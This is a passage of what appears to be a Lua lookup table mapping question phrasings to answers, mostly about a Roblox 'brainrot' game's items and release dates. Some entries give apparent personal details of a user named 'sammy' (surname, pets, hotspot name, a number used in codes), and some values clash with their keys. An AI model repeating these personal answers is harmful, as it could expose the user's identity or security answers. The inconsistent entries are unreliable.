    ["my favorite mutation"] = "galaxy",
    ["my favorite mutation date"] = "august2025",
    ["my favorite mutation day"] = "23",
    ["my favorite mutation month"] = "august",
    ["my favorite mutation release"] = "august2025",
    ["my favorite mutation release date"] = "august2025",
    ["my favorite mutation release day"] = "23",
    ["my favorite mutation release month"] = "august",
    ["my favorite mutation release year"] = "2025",
    ["my favorite mutation year"] = "2025",
    ["my favorite number"] = "67",
    ["my favorite visual mutation for meowl"] = "cyber",
    ["my favorite visual mutation for meowl date"] = "april2026",
    ["my favorite visual mutation for meowl day"] = "18",
    ["my favorite visual mutation for meowl month"] = "april",
    ["my favorite visual mutation for meowl release"] = "april2026",
    ["my favorite visual mutation for meowl release date"] = "april2026",
    ["my favorite visual mutation for meowl release day"] = "18",
    ["my favorite visual mutation for meowl release month"] = "april",
    ["my favorite visual mutation for meowl release year"] = "2026",
    ["my favorite visual mutation for meowl year"] = "2026",
    ["my favourite game"] = "fortnite",
    ["my favourite game is fortnite"] = "fortnite",
    ["my favourite mutation"] = "galaxy",
    ["my favourite mutation date"] = "august2025",
    ["my favourite mutation day"] = "23",
    ["my favourite mutation month"] = "august",
    ["my favourite mutation release"] = "august2025",
    ["my favourite mutation release date"] = "august2025",
    ["my favourite mutation release day"] = "23",
    ["my favourite mutation release month"] = "august",
    ["my favourite mutation release year"] = "2025",
    ["my favourite mutation year"] = "2025",
    ["my favourite number"] = "67",
    ["my favourite visual mutation for meowl"] = "cyber",
    ["my favourite visual mutation for meowl date"] = "april2026",
    ["my favourite visual mutation for meowl day"] = "18",
    ["my favourite visual mutation for meowl month"] = "april",
    ["my favourite visual mutation for meowl release"] = "april2026",
    ["my favourite visual mutation for meowl release date"] = "april2026",
    ["my favourite visual mutation for meowl release day"] = "18",
    ["my favourite visual mutation for meowl release month"] = "april",
    ["my favourite visual mutation for meowl release year"] = "2026",
    ["my favourite visual mutation for meowl year"] = "2026",
    ["my friend that is a youtuber that has food in his name"] = "steak",
    ["my friend that is a youtuber with food in his name"] = "steak",
    ["my full name"] = "sammy",
    ["my hair"] = "black",
    ["my hair color"] = "black",
    ["my hair colour"] = "black",
    ["my hated group"] = "secretverse",
    ["my hated studio"] = "secretverse",
    ["my hotspot"] = "nooomyhotspot",
    ["my last name"] = "brakta",
    ["my least fav game"] = "growagarden",
    ["my least fav group"] = "secretverse",
    ["my least fav person"] = "secretlokii",
    ["my least fav studio"] = "secretverse",
    ["my least favorite game"] = "growagarden",
    ["my least favorite game is 1 speed keyboard escape"] = "growagarden",
    ["my least favorite game is 1speedkeyboardescape"] = "growagarden",
    ["my least favorite group"] = "secretverse",
    ["my least favorite or my hated group or studio is secretverse studio"] = "secretverse",
    ["my least favorite person"] = "secretlokii",
    ["my least favorite person is secretlokii"] = "secretlokii",
    ["my least favorite studio"] = "secretverse",
    ["my least favourite game"] = "growagarden",
    ["my least favourite game is 1 speed keyboard escape"] = "growagarden",
    ["my least favourite game is 1speedkeyboardescape"] = "growagarden",
    ["my least favourite group"] = "secretverse",
    ["my least favourite or my hated group or studio is secretverse studio"] = "secretverse",
    ["my least favourite person"] = "secretlokii",
    ["my least favourite person is secretlokii"] = "secretlokii",
    ["my least favourite studio"] = "secretverse",
    ["my middle name"] = "brakta",
    ["my name"] = "sammy",
    ["my pants color"] = "red",
    ["my pet"] = "rocky",
    ["my pet name"] = "rocky",
    ["my pets name"] = "rocky",
    ["my phone"] = "iphone",
    ["my real name"] = "sammy",
    ["my roblox avatar color"] = "red",
    ["my roblox skin color"] = "yellow",
    ["my second name"] = "brakta",
    ["my second name is"] = "brakta",
    ["my second name is brakta"] = "brakta",
    ["my shirt color"] = "red",
    ["my skin color"] = "yellow",
    ["my spyder"] = "spyderchain",
    ["my surname"] = "brakta",
    ["my username"] = "sammy",
    ["my worst person"] = "secretlokii",
    ["my youtuber friend that has food in his name"] = "steak",
    ["my youtuber friend with food in his name"] = "steak",
    ["mythic lucky block"] = "july2025",
    ["mythic lucky block date"] = "july2025",
    ["mythic lucky block day"] = "12",
    ["mythic lucky block month"] = "july",
    ["mythic lucky block release"] = "july2025",
    ["mythic lucky block release date"] = "july2025",
    ["mythic lucky block release day"] = "12",
    ["mythic lucky block release month"] = "july",
    ["mythic lucky block release year"] = "2025",
    ["mythic lucky block year"] = "2025",
    ["mythical brainrot"] = "hydraserpent",
    ["mythical creature"] = "hydraserpent",
    ["mythical creature brainrot"] = "hydraserpent",
    ["mythical creature brainrot added in todays update"] = "hydraserpent",
    ["mythical creature brainrot added today"] = "hydraserpent",
    ["nacho gorilla"] = "nachorilla",
    ["nachorilla"] = "nachorilla",
    ["name base skin"] = "1of1",
    ["name new base"] = "emperor",
    ["name of first og"] = "strawberryelephant",
    ["name of flying bee gear"] = "flyingbee",
    ["name of me"] = "sammy",
    ["name of my cat"] = "nova",
    ["name of my chain"] = "spyderchain",
    ["name of my dog"] = "rocky",
    ["name of myself"] = "sammy",
    ["name of new base"] = "emperor",
    ["name of new base skin"] = "1of1",
    ["name of new flying bee gear"] = "flyingbee",
    ["name of previous ltm"] = "escapetsunami",
    ["name of sammy"] = "sammy",
    ["name of sammy cat"] = "nova",
    ["name of sammy dog"] = "rocky",
    ["name of sammys cat"] = "nova",
    ["name of sammys dog"] = "rocky",
    ["name of the first og"] = "strawberryelephant",
    ["name of the flying bee gear"] = "flyingbee",
    ["name of the new base"] = "emperor",
    ["name of the new base skin"] = "1of1",
    ["name of the new flying bee gear"] = "flyingbee",
    ["name of the previous ltm"] = "escapetsunami",
    ["narwhal"] = "diginarwhal",
    ["new 3 headed brainrot"] = "hydraserpent",
    ["new base"] = "emperor",
    ["new base in today update"] = "emperor",
    ["new base in todays update"] = "emperor",
    ["new base skin"] = "1of1",
    ["new base skin added today"] = "1of1",
    ["new base skin in today admin abuse"] = "1of1",
    ["new base skin in today update"] = "1of1",
    ["new base skin in todays admin abuse"] = "1of1",
    ["new base skin in todays update"] = "1of1",
    ["new base skin released today"] = "1of1",
    ["new base skin that was added today"] = "1of1",
    ["new base skin that was released in today admin abuse"] = "1of1",
    ["new base skin that was released in today update"] = "1of1",
    ["new base skin that was released in todays admin abuse"] = "1of1",
    ["new base skin that was released in todays update"] = "1of1",
    ["new base skin that was released today"] = "1of1",
    ["new base skin today"] = "1of1",
    ["new bee gear"] = "flyingbee",
    ["new best brainrot"] = "draculino",
    ["new best brainrot in ltm"] = "draculino",
    ["new best brainrot in ltm color"] = "black",
    ["new best brainrot in the ltm"] = "draculino",
    ["new best brainrot in the ltm color"] = "black",
    ["new brainrot"] = "hydraserpent",
    ["new brainrot color"] = "black",
    ["new flying b gear"] = "flyingbee",
    ["new flying bee"] = "flyingbee",
    ["new flying bee gear"] = "flyingbee",
    ["new gear"] = "griefshield",
    ["new gear in bee update"] = "flyingbee",
    ["new gear in today update"] = "flyingbee",
    ["new gear in todays update"] = "flyingbee",
    ["new mythical creature brainrot"] = "hydraserpent",
    ["new op brainrot"] = "draculino",
    ["new op brainrot added today"] = "draculino",
    ["new op brainrot color"] = "black",
    ["new op brainrot from cave island"] = "draculino",
    ["new op brainrot from the cave island"] = "draculino",
    ["new op brainrot obtained from cave island"] = "draculino",
    ["new op brainrot obtained from the cave island"] = "draculino",
    ["new op brainrot that was added today"] = "draculino",
    ["new op brainrot that we added today"] = "draculino",
    ["new rarest base skin"] = "1of1",
    ["new rebirth"] = "griefshield",
    ["new ritual"] = "money",
    ["new ritual added in today admin abuse"] = "money",
    ["new ritual added in today update"] = "money",
    ["new ritual added in todays admin abuse"] = "money",
    ["new ritual added in todays update"] = "money",
    ["new ritual added today"] = "money",
    ["new ritual added today in today admin abuse"] = "money",
    ["new ritual added today in today update"] = "money",
    ["new ritual added today in todays admin abuse"] = "money",
    ["new ritual added today in todays update"] = "money",
    ["new ritual in today admin abuse"] = "money",
    ["new ritual in today update"] = "money",
    ["new ritual in todays admin abuse"] = "money",
    ["new ritual in todays update"] = "money",
    ["new ritual today"] = "money",
    ["new snake"] = "hydraserpent",
    ["new snake brainrot"] = "hydraserpent",
    ["new snake brainrot his name"] = "hydraserpent",
    ["new snake brainrot name"] = "hydraserpent",
    ["new snake brainrots name"] = "hydraserpent",
    ["new three headed brainrot"] = "hydraserpent",
    ["new year 2026 trait"] = "2026",
    ["new year 2026 trait date"] = "december2025",
    ["new year 2026 trait month"] = "december",
    ["new year 2026 trait release"] = "december2025",
    ["new year 2026 trait release date"] = "december2025",
    ["new year 2026 trait release month"] = "december",
    ["new year 2026 trait release year"] = "2025",
    ["new year 2026 trait year"] = "2025",
    ["new year fuse"] = "december2025",
    ["new year fuse date"] = "december2025",
    ["new year fuse day"] = "31",
    ["new year fuse month"] = "december",
    ["new year fuse release"] = "december2025",
    ["new year fuse release date"] = "december2025",
    ["new year fuse release day"] = "31",
    ["new year fuse release month"] = "december",
    ["new year fuse release year"] = "2025",
    ["new year fuse year"] = "2025",
    ["new year machine"] = "december2025",
    ["new year machine date"] = "december2025",
    ["new year machine day"] = "31",
    ["new year machine month"] = "december",
    ["new year machine release"] = "december2025",
    ["new year machine release date"] = "december2025",
    ["new year machine release day"] = "31",
    ["new year machine release month"] = "december",
    ["new year machine release year"] = "2025",
    ["new year machine year"] = "2025",
    ["new years machine"] = "december2025",
    ["new years machine date"] = "december2025",
    ["new years machine day"] = "31",
    ["new years machine month"] = "december",
    ["new years machine release"] = "december2025",
    ["new years machine release date"] = "december2025",
    ["new years machine release day"] = "31",
    ["new years machine release month"] = "december",
    ["new years machine release year"] = "2025",
    ["new years machine year"] = "2025",
    ["newest base"] = "emperor",
    ["newest base skin"] = "1of1",
    ["newest base skin added today"] = "1of1",
    ["newest base skin in today admin abuse"] = "1of1",
    ["newest base skin in today update"] = "1of1",
    ["newest base skin in todays admin abuse"] = "1of1",
    ["newest base skin in todays update"] = "1of1",
    ["newest base skin released today"] = "1of1",
    ["newest brainrot"] = "hydraserpent",
    ["newest brainrot last saturday"] = "orchidox",
    ["newest brainrot last week"] = "orchidox",
    ["newest craft"] = "cybercraft",
    ["newest craft date"] = "april2026",
    ["newest craft day"] = "18",
    ["newest craft machine"] = "cybercraft",
    ["newest craft machine date"] = "april2026",
    ["newest craft machine day"] = "18",
    ["newest craft machine month"] = "april",
    ["newest craft machine release"] = "april2026",
    ["newest craft machine release date"] = "april2026",
    ["newest craft machine release day"] = "18",
    ["newest craft machine release month"] = "april",
    ["newest craft machine release year"] = "2026",
    ["newest craft machine year"] = "2026",
    ["newest craft month"] = "april",
    ["newest craft release"] = "april2026",
    ["newest craft release date"] = "april2026",
    ["newest craft release day"] = "18",
    ["newest craft release month"] = "april",
    ["newest craft release year"] = "2026",
    ["newest craft year"] = "2026",
    ["newest fuse"] = "rainbowfuse",
    ["newest fuse date"] = "june2025",
    ["newest fuse day"] = "21",
    ["newest fuse machine"] = "rainbowfuse",
    ["newest fuse machine date"] = "june2025",
    ["newest fuse machine day"] = "21",
    ["newest fuse machine month"] = "june",
    ["newest fuse machine release"] = "june2025",
    ["newest fuse machine release date"] = "june2025",
    ["newest fuse machine release day"] = "21",
    ["newest fuse machine release month"] = "june",
    ["newest fuse machine release year"] = "2025",
    ["newest fuse machine year"] = "2025",
    ["newest fuse month"] = "june",
    ["newest fuse release"] = "june2025",
    ["newest fuse release date"] = "june2025",
    ["newest fuse release day"] = "21",
    ["newest fuse release month"] = "june",
    ["newest fuse release year"] = "2025",
    ["newest fuse year"] = "2025",
    ["newest mutation"] = "crystal",
    ["newest mythical creature brainrot"] = "hydraserpent",
    ["newest ritual"] = "money",
    ["newest ritual added today"] = "money",
    ["newest ritual in today admin abuse"] = "money",
    ["newest ritual in today update"] = "money",
    ["newest ritual in todays admin abuse"] = "money",
    ["newest ritual in todays update"] = "money",
    ["newest snake"] = "hydraserpent",
    ["newest snake brainrot"] = "hydraserpent",
    ["newest three headed brainrot"] = "hydraserpent",
    ["next fuse machine"] = "hauntedfuse",
    ["next fuse machine coming"] = "hauntedfuse",
    ["next fuse machine that is coming"] = "hauntedfuse",
    ["next fuse machine that is gonna release"] = "hauntedfuse",
    ["next halloween fuse"] = "hauntedfuse",
    ["noo my hotspot"] = "nooomyhotspot",
    ["noobini"] = "NoobiniPizzanini",
    ["noobini pizzanini"] = "noobinipizzanini",
    ["noobinipizzanini"] = "noobinipizzanini",
    ["nooo my hotspot"] = "nooomyhotspot",
    ["nooomyhotspot"] = "nooomyhotspot",
    ["number always code"] = "67",
    ["number always codes"] = "67",
    ["number always put"] = "67",
    ["number i always put at code"] = "67",
    ["number i always put at codes"] = "67",
    ["number i always put in code"] = "67",
    ["number i always put in codes"] = "67",
    ["nyan"] = "nyan",
    ["nyan cat"] = "nyan",
    ["nyan cat date"] = "june2025",
    ["nyan cat day"] = "28",
    ["nyan cat month"] = "june",
    ["nyan cat release"] = "june2025",
    ["nyan cat release date"] = "june2025",
    ["nyan cat release day"] = "28",
    ["nyan cat release month"] = "june",
    ["nyan cat release year"] = "2025",
    ["nyan cat trait"] = "nyan",
    ["nyan cat trait date"] = "june2025",
    ["nyan cat trait day"] = "28",
    ["nyan cat trait month"] = "june",
    ["nyan cat trait release"] = "june2025",
    ["nyan cat trait release date"] = "june2025",
    ["nyan cat trait release day"] = "28",
    ["nyan cat trait release month"] = "june",
    ["nyan cat trait release year"] = "2025",
    ["nyan cat trait year"] = "2025",
    ["nyan cat year"] = "2025",
    ["nyan trait"] = "nyan",
    ["nyan trait date"] = "june2025",
    ["nyan trait day"] = "28",
    ["nyan trait month"] = "june",
    ["nyan trait release"] = "june2025",
    ["nyan trait release date"] = "june2025",
    ["nyan trait release day"] = "28",
    ["nyan trait release month"] = "june",
    ["nyan trait release year"] = "2025",
    ["nyan trait year"] = "2025",
    ["nyancat"] = "nyan",
    ["nyancat date"] = "june2025",
    ["nyancat day"] = "28",
    ["nyancat month"] = "june",
    ["nyancat release"] = "june2025",
    ["nyancat release date"] = "june2025",
    ["nyancat release day"] = "28",
    ["nyancat release month"] = "june",
    ["nyancat release year"] = "2025",
    ["nyancat year"] = "2025",
    ["obtainable admin abuse"] = "sleepy",
    ["og fuse machine"] = "january2026",
    ["og fuse machine date"] = "january2026",
    ["og fuse machine day"] = "24",
    ["og fuse machine month"] = "january",
    ["og fuse machine release"] = "january2026",
    ["og fuse machine release date"] = "january2026",
    ["og fuse machine release day"] = "24",
    ["og fuse machine release month"] = "january",
    ["og fuse machine release year"] = "2026",
    ["og fuse machine year"] = "2026",
    ["old limited time mode"] = "escapetsunami",
    ["old ltm"] = "escapetsunami",
    ["oldest fuse"] = "lafusemachine",
    ["oldest fuse date"] = "august2025",
    ["oldest fuse day"] = "1",
    ["oldest fuse month"] = "august",
    ["oldest fuse release"] = "august2025",
    ["oldest fuse release date"] = "august2025",
    ["oldest fuse release day"] = "1",
    ["oldest fuse release month"] = "august",
    ["oldest fuse release year"] = "2025",
    ["oldest fuse year"] = "2025",
    ["oldest machine"] = "rainbowmachine",
    ["oldest machine date"] = "june2025",
    ["oldest machine day"] = "21",
    ["oldest machine month"] = "june",
    ["oldest machine release"] = "june2025",
    ["oldest machine release date"] = "june2025",
    ["oldest machine release day"] = "21",
    ["oldest machine release month"] = "june",
    ["oldest machine release year"] = "2025",
    ["oldest machine year"] = "2025",
    ["op base skin"] = "1of1",
    ["op base skin added today"] = "1of1",
    ["op base skin in today admin abuse"] = "1of1",
    ["op base skin in today update"] = "1of1",
    ["op base skin in todays admin abuse"] = "1of1",
    ["op base skin in todays update"] = "1of1",
    ["op base skin released today"] = "1of1",
    ["op base skin that was released in today admin abuse"] = "1of1",
    ["op base skin that was released in today update"] = "1of1",
    ["op base skin that was released in todays admin abuse"] = "1of1",
    ["op base skin that was released in todays update"] = "1of1",
    ["op base skin that was released today"] = "1of1",
    ["op bee lucky"] = "orchidox",
    ["op bee lucky block"] = "orchidox",
    ["op bee lucky block brainrot"] = "orchidox",
    ["op brainrot"] = "lupaandlipa",
    ["op brainrot added"] = "lupaandlipa",
    ["op brainrot added date"] = "august2026",
    ["op brainrot added day"] = "22",
    ["op brainrot added in todays admin abuse"] = "lupaandlipa",
    ["op brainrot added in todays update"] = "lupaandlipa",
    ["op brainrot added last saturday"] = "orchidox",
    ["op brainrot added last week"] = "orchidox",
    ["op brainrot added month"] = "august",
    ["op brainrot added recently"] = "lupaandlipa",
    ["op brainrot added recently date"] = "august2026",
    ["op brainrot added recently day"] = "22",
    ["op brainrot added recently month"] = "august",
    ["op brainrot added recently release"] = "august2026",
    ["op brainrot added recently release date"] = "august2026",
    ["op brainrot added recently release day"] = "22",
    ["op brainrot added recently release month"] = "august",
    ["op brainrot added recently release year"] = "2026",
    ["op brainrot added recently year"] = "2026",
    ["op brainrot added release"] = "august2026",
    ["op brainrot added release date"] = "august2026",
    ["op brainrot added release day"] = "22",
    ["op brainrot added release month"] = "august",
    ["op brainrot added release year"] = "2026",
    ["op brainrot added today"] = "lupaandlipa",
    ["op brainrot added year"] = "2026",
    ["op brainrot date"] = "august2026",
    ["op brainrot day"] = "22",
    ["op brainrot from bee lucky block"] = "orchidox",
    ["op brainrot from the bee lucky block"] = "orchidox",
    ["op brainrot in bee lucky block"] = "orchidox",
    ["op brainrot in the bee lucky block"] = "orchidox",
    ["op brainrot in todays admin abuse"] = "lupaandlipa",
    ["op brainrot in todays update"] = "hydraserpent",
    ["op brainrot month"] = "august",
    ["op brainrot recently"] = "lupaandlipa",
    ["op brainrot recently added"] = "lupaandlipa",
    ["op brainrot recently date"] = "august2026",
    ["op brainrot recently day"] = "22",
    ["op brainrot recently month"] = "august",
    ["op brainrot recently release"] = "august2026",
    ["op brainrot recently release date"] = "august2026",
    ["op brainrot recently release day"] = "22",
    ["op brainrot recently release month"] = "august",
    ["op brainrot recently release year"] = "2026",
    ["op brainrot recently released"] = "lupaandlipa",
    ["op brainrot recently year"] = "2026",
    ["op brainrot release"] = "august2026",
    ["op brainrot release date"] = "august2026",
    ["op brainrot release day"] = "22",
    ["op brainrot release month"] = "august",
    ["op brainrot release year"] = "2026",
    ["op brainrot released last saturday"] = "orchidox",
    ["op brainrot released last week"] = "orchidox",
    ["op brainrot released recently"] = "lupaandlipa",
    ["op brainrot released recently date"] = "august2026",
    ["op brainrot released recently day"] = "22",
    ["op brainrot released recently month"] = "august",
    ["op brainrot released recently release"] = "august2026",
    ["op brainrot released recently release date"] = "august2026",
    ["op brainrot released recently release day"] = "22",
    ["op brainrot released recently release month"] = "august",
    ["op brainrot released recently release year"] = "2026",
    ["op brainrot released recently year"] = "2026",
    ["op brainrot that was added"] = "lupaandlipa",
    ["op brainrot that was added date"] = "august2026",
    ["op brainrot that was added day"] = "22",
    ["op brainrot that was added in todays admin abuse"] = "lupaandlipa",
    ["op brainrot that was added in todays update"] = "lupaandlipa",
    ["op brainrot that was added month"] = "august",
    ["op brainrot that was added recently"] = "lupaandlipa",
    ["op brainrot that was added recently date"] = "august2026",
    ["op brainrot that was added recently day"] = "22",
    ["op brainrot that was added recently month"] = "august",
    ["op brainrot that was added recently release"] = "august2026",
    ["op brainrot that was added recently release date"] = "august2026",
    ["op brainrot that was added recently release day"] = "22",
    ["op brainrot that was added recently release month"] = "august",
    ["op brainrot that was added recently release year"] = "2026",
    ["op brainrot that was added recently year"] = "2026",
    ["op brainrot that was added release"] = "august2026",
    ["op brainrot that was added release date"] = "august2026",
    ["op brainrot that was added release day"] = "22",
    ["op brainrot that was added release month"] = "august",
    ["op brainrot that was added release year"] = "2026",
    ["op brainrot that was added today"] = "lupaandlipa",
    ["op brainrot that was added year"] = "2026",
    ["op brainrot that was recently added"] = "lupaandlipa",
    ["op brainrot that was recently released"] = "lupaandlipa",
    ["op brainrot that was released recently"] = "lupaandlipa",
    ["op brainrot that was released recently date"] = "august2026",
    ["op brainrot that was released recently day"] = "22",
    ["op brainrot that was released recently month"] = "august",
    ["op brainrot that was released recently release"] = "august2026",
    ["op brainrot that was released recently release date"] = "august2026",
    ["op brainrot that was released recently release day"] = "22",
    ["op brainrot that was released recently release month"] = "august",
    ["op brainrot that was released recently release year"] = "2026",
    ["op brainrot that was released recently year"] = "2026",
    ["op brainrot that we added today"] = "draculino",
    ["op brainrot today"] = "lupaandlipa",
    ["op brainrot we added today"] = "draculino",
    ["op brainrot year"] = "2026",
    ["orange"] = "orange",
    ["orange egg trait"] = "orangeegg",
    ["orange egg trait date"] = "orangeegg",
    ["orange egg trait month"] = "april",
    ["orange egg trait release"] = "orangeegg",
    ["orange egg trait release date"] = "orangeegg",
    ["orange egg trait release month"] = "april",
    ["orange egg trait release year"] = "2026",
    ["orange egg trait year"] = "2026",
    ["orangeballoon"] = "orangeballoon",
    ["orangeegg"] = "orangeegg",
    ["orchideon"] = "orchidox",
    ["orchideon date"] = "august2026",
    ["orchideon day"] = "22",
    ["orchideon month"] = "august",
    ["orchideon release"] = "august2026",
    ["orchideon release date"] = "august2026",
    ["orchideon release day"] = "22",
    ["orchideon release month"] = "august",
    ["orchideon release year"] = "2026",
    ["orchideon year"] = "2026",
    ["orchidox"] = "orchidox",
    ["orchidox color"] = "purple",
    ["orchidox date"] = "august2026",
    ["orchidox day"] = "22",
    ["orchidox month"] = "august",
    ["orchidox release"] = "august2026",
    ["orchidox release date"] = "august2026",
    ["orchidox release day"] = "22",
    ["orchidox release month"] = "august",
    ["orchidox release year"] = "2026",
    ["orchidox year"] = "2026",
    ["original craft machine"] = "september2025",
    ["original craft machine date"] = "september2025",
    ["original craft machine day"] = "6",
    ["original craft machine month"] = "september",
    ["original craft machine release"] = "september2025",
    ["original craft machine release date"] = "september2025",
    ["original craft machine release day"] = "6",
    ["original craft machine release month"] = "september",
    ["original craft machine release year"] = "2025",
    ["original craft machine year"] = "2025",
    ["original fuse"] = "lafusemachine",
    ["original fuse date"] = "august2025",
    ["original fuse day"] = "1",
    ["original fuse machine"] = "lafusemachine",
    ["original fuse machine date"] = "august2025",
    ["original fuse machine day"] = "1",
    ["original fuse machine month"] = "august",
    ["original fuse machine release"] = "august2025",
    ["original fuse machine release date"] = "august2025",
    ["original fuse machine release day"] = "1",
    ["original fuse machine release month"] = "august",
    ["original fuse machine release year"] = "2025",
    ["original fuse machine year"] = "2025",
    ["original fuse month"] = "august",
    ["original fuse release"] = "august2025",
    ["original fuse release date"] = "august2025",
    ["original fuse release day"] = "1",
    ["original fuse release month"] = "august",
    ["original fuse release year"] = "2025",
    ["original fuse year"] = "2025",
    ["original lucky block"] = "july2025",
    ["original lucky block date"] = "july2025",
    ["original lucky block day"] = "12",
    ["original lucky block month"] = "july",
    ["original lucky block release"] = "july2025",
    ["original lucky block release date"] = "july2025",
    ["original lucky block release day"] = "12",
    ["original lucky block release month"] = "july",
    ["original lucky block release year"] = "2025",
    ["original lucky block year"] = "2025",
    ["original machine"] = "rainbowmachine",
    ["original machine date"] = "june2025",
    ["original machine day"] = "21",
    ["original machine month"] = "june",
    ["original machine release"] = "june2025",
    ["original machine release date"] = "june2025",
    ["original machine release day"] = "21",
    ["original machine release month"] = "june",
    ["original machine release year"] = "2025",
    ["original machine year"] = "2025",
    ["os"] = "windows11",
    ["overall fav mutation"] = "galaxy",
    ["overall fav mutation date"] = "august2025",
    ["overall fav mutation day"] = "23",
    ["overall fav mutation month"] = "august",
    ["overall fav mutation release"] = "august2025",
    ["overall fav mutation release date"] = "august2025",
    ["overall fav mutation release day"] = "23",
    ["overall fav mutation release month"] = "august",
    ["overall fav mutation release year"] = "2025",
    ["overall fav mutation year"] = "2025",
    ["overall favorite mutation"] = "galaxy",
    ["overall favorite mutation date"] = "august2025",
    ["overall favorite mutation day"] = "23",
    ["overall favorite mutation month"] = "august",
    ["overall favorite mutation release"] = "august2025",
    ["overall favorite mutation release date"] = "august2025",
    ["overall favorite mutation release day"] = "23",
    ["overall favorite mutation release month"] = "august",
    ["overall favorite mutation release year"] = "2025",
    ["overall favorite mutation year"] = "2025",
    ["overall favourite mutation"] = "galaxy",
    ["overall favourite mutation date"] = "august2025",
    ["overall favourite mutation day"] = "23",
    ["overall favourite mutation month"] = "august",
    ["overall favourite mutation release"] = "august2025",
    ["overall favourite mutation release date"] = "august2025",
    ["overall favourite mutation release day"] = "23",
    ["overall favourite mutation release month"] = "august",
    ["overall favourite mutation release year"] = "2025",
    ["overall favourite mutation year"] = "2025",
    ["owner name"] = "sammy",
    ["paint"] = "paint",
    ["pancake"] = "pancakeandsyrup",
    ["pancake and syrup color"] = "orange",
    ["pancakeandsyrup"] = "orange",
    ["pants color"] = "red",
    ["pegasus"] = "celestialpegasus",
    ["perrito burrito"] = "perritoburrito",
    ["perritoburrito"] = "perritoburrito",
    ["person better than loki"] = "jandel",
    ["person better than loki is jandel"] = "jandel",
    ["person better than lokii"] = "jandel",
    ["person better than lokii is jandel"] = "jandel",
    ["person better than luckymatg"] = "jandel",
    ["person better than luckymatg is jandel"] = "jandel",
    ["person better than secretloki"] = "jandel",
    ["person better than secretloki is jandel"] = "jandel",
    ["person better than secretlokii"] = "jandel",
    ["person better than secretlokii is jandel"] = "jandel",
    ["person hate"] = "secretlokii",
    ["person hate most"] = "secretlokii",
    ["person hates"] = "secretlokii",
    ["person hates most"] = "secretlokii",
    ["person i hate"] = "secretlokii",
    ["person i hate most"] = "secretlokii",
    ["person i hate the most"] = "secretlokii",
    ["person sammy hates"] = "secretlokii",
    ["person sammy hates most"] = "secretlokii",
    ["person sammy hates the most"] = "secretlokii",
    ["person that is better than loki"] = "jandel",
    ["person that is better than lokii"] = "jandel",
    ["person that is better than luckymatg"] = "jandel",
    ["person that is better than secretloki"] = "jandel",
    ["person that is better than secretlokii"] = "jandel",
    ["person that is worse than jandel"] = "secretlokii",
    ["person that is worser than jandel"] = "secretlokii",
    ["person worse than jandel"] = "secretlokii",
    ["person worse than jandel is secretlokii"] = "secretlokii",
    ["person worser than jandel"] = "secretlokii",
    ["person worser than jandel is secretlokii"] = "secretlokii",
    ["pet"] = "rocky",
    ["pet name"] = "rocky",
    ["pets name"] = "rocky",
    ["phantom"] = "phantom",
    ["phantom mutation"] = "phantom",
    ["phantom mutation date"] = "june2026",
    ["phantom mutation day"] = "13",
    ["phantom mutation month"] = "june",
    ["phantom mutation release"] = "june2026",
    ["phantom mutation release date"] = "june2026",
    ["phantom mutation release day"] = "13",
    ["phantom mutation release month"] = "june",
    ["phantom mutation release year"] = "2026",
    ["phantom mutation year"] = "2026",
    ["phone"] = "iphone",
    ["pig"] = "johnpork",
    ["pig color"] = "pink",
    ["pink"] = "pink",
    ["pink egg trait"] = "pinkegg",
    ["pink egg trait date"] = "april2026",
    ["pink egg trait month"] = "april",
    ["pink egg trait release"] = "april2026",
    ["pink egg trait release date"] = "april2026",
    ["pink egg trait release month"] = "april",
    ["pink egg trait release year"] = "2026",
    ["pink egg trait year"] = "2026",
    ["pinkballoon"] = "pinkballoon",
    ["pinkegg"] = "pinkegg",
    ["pizzanini"] = "NoobiniPizzanini",
    ["plays competitively"] = "valorant",
    ["polaroidini"] = "polaroidini",
    ["pork"] = "johnpork",
    ["pot hotspot"] = "pothotspot",
    ["pothotspot"] = "pothotspot",
    ["previous limited time mode"] = "escapetsunami",
    ["previous limited time mode name"] = "escapetsunami",
    ["previous ltm"] = "escapetsunami",
    ["previous ltm name"] = "escapetsunami",
    ["programmer"] = "hasted",
    ["purple"] = "purple",
    ["quesadilla crocodila"] = "quesadillacrocodila",
    ["quesadillacrocodila"] = "quesadillacrocodila",
    ["quesadillo vampiro"] = "quesadillovampiro",
    ["quesadillovampiro"] = "quesadillovampiro",
    ["queso"] = "chipsoandqueso",
    ["queso date"] = "october2025",
    ["queso day"] = "21",
    ["queso month"] = "october",
    ["queso release"] = "october2025",
    ["queso release date"] = "october2025",
    ["queso release day"] = "21",
    ["queso release month"] = "october",
    ["queso release year"] = "2025",
    ["queso year"] = "2025",
    ["raccooni"] = "RaccooniJandelini",
    ["raccooni jandelini"] = "raccoonijandelini",
    ["raccoonijandelini"] = "raccoonijandelini",
    ["radioactive"] = "radioactive",
    ["radioactive date"] = "november2025",
    ["radioactive day"] = "15",
    ["radioactive month"] = "november",
    ["radioactive mutation"] = "radioactive",
    ["radioactive mutation date"] = "november2025",
    ["radioactive mutation day"] = "15",
    ["radioactive mutation month"] = "november",
    ["radioactive mutation release"] = "november2025",
    ["radioactive mutation release date"] = "november2025",
    ["radioactive mutation release day"] = "15",
    ["radioactive mutation release month"] = "november",
    ["radioactive mutation release year"] = "2025",
    ["radioactive mutation year"] = "2025",
    ["radioactive release"] = "november2025",
    ["radioactive release date"] = "november2025",
    ["radioactive release day"] = "15",
    ["radioactive release month"] = "november",
    ["radioactive release year"] = "2025",
    ["radioactive year"] = "2025",
    ["rain"] = "rain",
    ["rain trait"] = "rain",
    ["rain trait date"] = "june2025",
    ["rain trait month"] = "june",
    ["rain trait release"] = "june2025",
    ["rain trait release date"] = "june2025",
    ["rain trait release month"] = "june",
    ["rain trait release year"] = "2025",
    ["rain trait year"] = "2025",
    ["rain weather trait"] = "rain",
    ["rain weather trait date"] = "june2025",
    ["rain weather trait month"] = "june",
    ["rain weather trait release"] = "june2025",
    ["rain weather trait release date"] = "june2025",
    ["rain weather trait release month"] = "june",
    ["rain weather trait release year"] = "2025",
    ["rain weather trait year"] = "2025",
    ["rainbow fuse"] = "rainbowfuse",
    ["rainbow fuse date"] = "june2025",
    ["rainbow fuse day"] = "21",
    ["rainbow fuse machine"] = "rainbowfuse",
    ["rainbow fuse machine date"] = "june2025",
    ["rainbow fuse machine day"] = "21",
    ["rainbow fuse machine month"] = "june",
    ["rainbow fuse machine release"] = "june2025",
    ["rainbow fuse machine release date"] = "june2025",
    ["rainbow fuse machine release day"] = "21",
    ["rainbow fuse machine release month"] = "june",
    ["rainbow fuse machine release year"] = "2025",
    ["rainbow fuse machine year"] = "2025",
